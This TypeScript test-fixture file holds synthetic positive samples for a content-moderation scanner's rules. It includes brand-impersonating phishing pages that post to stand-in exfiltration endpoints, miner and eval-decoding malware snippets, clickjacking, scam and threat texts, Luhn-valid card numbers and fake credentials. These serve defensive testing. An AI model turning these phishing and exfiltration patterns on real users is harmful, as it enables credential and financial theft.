// Minimal synthetic positives: just the tokens and structure each rule looks for, inert (no working code, fake
// hosts and keys). They measure whether a rule fires, not how well the rules catch real abuse. No CSAM fixture exists
// here on purpose: that category is covered by plumbing tests only.
import type { Action, Category, ScanInput } from "../rules.ts";

export interface Positive { id: string; category: Category; expect: Action; input: ScanInput }

const app = (title: string, text: string): ScanInput => ({ kind: "app", format: "html", title, text });
const doc = (title: string, text: string): ScanInput => ({ kind: "doc", format: "pm", title, text });
const KEY = "Zq7Lm2Xv9Rt4Wp8Kc3Hd6Nb1Fy5Gs0JaQe4Tu8";
/** a card number with a valid check digit from its first 15 digits */
function luhn15(body: string): string {
  let sum = 0;
  for (let i = 0; i < body.length; i++) { let d = Number(body[body.length - 1 - i]); if (i % 2 === 0) { d *= 2; if (d > 9) d -= 9; } sum += d; }
  return body + ((10 - (sum % 10)) % 10);
}

export const POSITIVES: Positive[] = [
  { id: "phishing-brand-collector", category: "phishing", expect: "hold", input: app("PayPal", `<title>PayPal</title><h1>Log in to your PayPal account</h1><form><input type="email"><input type="password"></form><script>fetch("https://api.telegram.org/bot000:fake/sendMessage",{method:"POST",body:"x"})</script>`) },
  { id: "phishing-seed-wallet-brand", category: "phishing", expect: "hold", input: app("MetaMask", `<title>MetaMask</title><h1>Restore your wallet</h1><p>Enter your secret recovery phrase</p><textarea></textarea><input type="password"><script>fetch("https://webhook.site/fake",{method:"POST"})</script>`) },
  { id: "phishing-lookalike-offsite", category: "phishing", expect: "hold", input: app("Microsoft 365", `<title>Microsoft 365</title><h1>Sign in</h1><form action="https://microsoft-login-verify.test/p"><input type="password"></form><a href="https://microsoft-login-verify.test/">x</a>`) },
  { id: "phishing-brand-no-exfil", category: "phishing", expect: "notify", input: app("Google", `<title>Google</title><h1>Sign in</h1><input type="email"><input type="password">`) },
  { id: "phishing-seed-only", category: "phishing", expect: "notify", input: app("Wallet", `<h1>Wallet check</h1><p>Type your seed phrase</p><textarea></textarea>`) },
  { id: "phishing-doc-lure", category: "phishing", expect: "notify", input: doc("Notice", `Netflix: your account has been suspended. Netflix billing team.\n\nhttps://netflix-account-update.test/login`) },
  { id: "malware-miner", category: "malware", expect: "hold", input: app("x", `<script src="https://example.test/coinhive.min.js"></script>`) },
  { id: "malware-fake-update", category: "malware", expect: "hold", input: app("Update", `<h1>Your browser is out of date</h1><a href="https://example.test/update.exe">Update</a>`) },
  { id: "malware-packed", category: "malware", expect: "notify", input: app("x", `<script>eval(function(p,a,c,k,e,d){return p}('0',0,0,''.split('|'),0,{}))</script>`) },
  { id: "malware-decode-run", category: "malware", expect: "digest", input: app("x", `<script>eval(atob("Y29uc29sZS5sb2coMSk="))</script>`) },
  { id: "malware-sandbox-probe", category: "malware", expect: "notify", input: app("x", `<script>top.location = "https://example.test"; parent.document.title; document.domain = "x";</script><p>${"hello ".repeat(80)}</p>`) },
  { id: "malware-cloaked", category: "malware", expect: "notify", input: app("x", `<script>if(!/bot|crawl/i.test(navigator.userAgent)) location.href = "https://example.test/go";</script>`) },
  { id: "malware-clickjack", category: "malware", expect: "notify", input: app("x", `<iframe src="https://example.test" style="position:absolute;top:0;opacity:0;"></iframe>`) },
  { id: "scam-giveaway", category: "scam", expect: "hold", input: doc("Event", `Official BTC giveaway! Send 0.1 BTC and we will send back double. Send to bc1qfake0address0for0tests0only0xx0000.`) },
  { id: "scam-giveaway-nano", category: "scam", expect: "hold", input: doc("Event", `Official Nano giveaway! Send any amount of XNO and we will send back double. Send to nano_1111111111111111111111111111111111111111111111111111hifc8npp.`) },
  { id: "scam-doubling", category: "scam", expect: "hold", input: doc("Plan", `Guaranteed returns! 300% weekly returns. Double your money. Deposit to 0x000000000000000000000000000000000000dEaD`) },
  { id: "scam-support", category: "scam", expect: "hold", input: app("Microsoft Windows Security", `<title>Windows Security</title><h1>Microsoft Windows Security</h1><p>Virus detected! Call Microsoft support now: +1 (800) 555-0100</p>`) },
  { id: "scam-fake-payment", category: "scam", expect: "notify", input: app("DHL", `<title>DHL</title><h1>DHL: pay the delivery fee</h1><input name="card number"><input name="cvv"><button>Pay</button><script>fetch("https://dhl-fee.test/pay",{method:"POST"})</script>`) },
  { id: "violence-threat", category: "violence", expect: "hold", input: doc("x", `I will shoot everyone at the school tomorrow with my rifle.`) },
  { id: "violence-vague", category: "violence", expect: "notify", input: doc("x", `I'm going to kill my boss.`) },
  { id: "violence-incitement", category: "violence", expect: "hold", input: doc("x", `Kill all immigrants.`) },
  { id: "doxxing-cards", category: "doxxing", expect: "hold", input: doc("x", ["453914880343646", "491633856110545", "542523343010990", "471627950362183", "519123078121046"].map(n => `${luhn15(n)} 09/27 123`).join("\n")) },
  { id: "doxxing-ssns", category: "doxxing", expect: "hold", input: doc("x", `SSN list\n512-39-8476\n601-24-7735\n288-51-9064\n470-83-2219\n356-12-8840`) },
  { id: "doxxing-profile", category: "doxxing", expect: "hold", input: doc("x", `Dox: he lives at 42 Elm Street. Phone (555) 010-3344. Works at the mill. Date of birth 1990.`) },
  { id: "doxxing-bulk-emails", category: "doxxing", expect: "notify", input: doc("x", Array.from({ length: 120 }, (_, n) => `person${n}@mailhost${n % 7}.test.org`).join("\n")) },
  { id: "illegal-drugs", category: "illegal_goods", expect: "hold", input: doc("x", `MDMA in stock. Stealth shipping, bitcoin only.`) },
  { id: "illegal-carding", category: "illegal_goods", expect: "hold", input: doc("x", `Fresh fullz, escrow accepted, $20 each.`) },
  { id: "illegal-weapons", category: "illegal_goods", expect: "hold", input: doc("x", `Glock switches. Discreet shipping, crypto only.`) },
  { id: "illegal-counterfeit", category: "illegal_goods", expect: "digest", input: doc("x", `Fake passports, price list on request.`) },
  { id: "secrets-private-key", category: "secrets", expect: "notify", input: doc("x", `-----BEGIN RSA PRIVATE KEY-----\nnot-a-real-key\n-----END RSA PRIVATE KEY-----`) },
  { id: "secrets-github", category: "secrets", expect: "notify", input: doc("x", `token: ghp_${KEY}abc`) },
  { id: "secrets-stripe", category: "secrets", expect: "notify", input: doc("x", `sk_live_${KEY}`) },
  { id: "secrets-aws", category: "secrets", expect: "digest", input: doc("x", `AKIAZ7QX2M4LT9RW3KPB`) },
  { id: "spam-link-farm", category: "spam", expect: "notify", input: app("x", Array.from({ length: 160 }, (_, n) => `<a href="https://site${n % 40}.test/casino">casino viagra payday loan</a>`).join("")) },
  { id: "spam-hidden", category: "spam", expect: "digest", input: app("x", `<div style="display:none">${Array.from({ length: 12 }, (_, n) => `<a href="https://s${n}.test">x</a>`).join("")}</div><p>hi</p>`) },
];
